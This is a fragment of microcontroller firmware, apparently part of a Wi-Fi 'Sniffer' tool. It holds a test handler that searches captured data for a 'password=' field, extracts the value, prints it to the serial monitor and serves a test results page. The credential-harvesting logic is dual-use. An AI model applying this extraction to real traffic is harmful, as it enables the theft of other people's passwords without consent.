  // Look for password patterns
  bool passwordFound = false;
  for (int i = 0; i < length - 8 && !passwordFound; i++) {
    if ((data[i] == 'p' || data[i] == 'P') && 
        (data[i+1] == 'a' || data[i+1] == 'A') && 
        (data[i+2] == 's' || data[i+2] == 'S') && 
        (data[i+3] == 's' || data[i+3] == 'S') &&
        (data[i+4] == 'w' || data[i+4] == 'W') && 
        (data[i+5] == 'o' || data[i+5] == 'O') && 
        (data[i+6] == 'r' || data[i+6] == 'R') && 
        (data[i+7] == 'd' || data[i+7] == 'D') &&
        data[i+8] == '=') {
      
      Serial.println("\033[1;32m✓ Password pattern found in test data!\033[0m");
      
      // Extract password value
      String password = "";
      int start = i + 9;
      while (start < length && data[start] != '&' && data[start] != ' ' && data[start] != '\r' && data[start] != '\n') {
        password += (char)data[start];
        start++;
      }
      
      Serial.println("\033[1;32m✓ Extracted password: \033[0m" + password);
      passwordFound = true;
    }
  }
  
  if (!passwordFound) {
    Serial.println("\033[1;31m✗ Password pattern NOT found in test data\033[0m");
  }
  
  String response = "<h1>Password Detection Test</h1>";
  response += "<p>Test completed. Check Serial Monitor for results.</p>";
  response += "<p><a href='/'>Back to Sniffer</a></p>";
  
  server.send(200, "text/html", response);
}
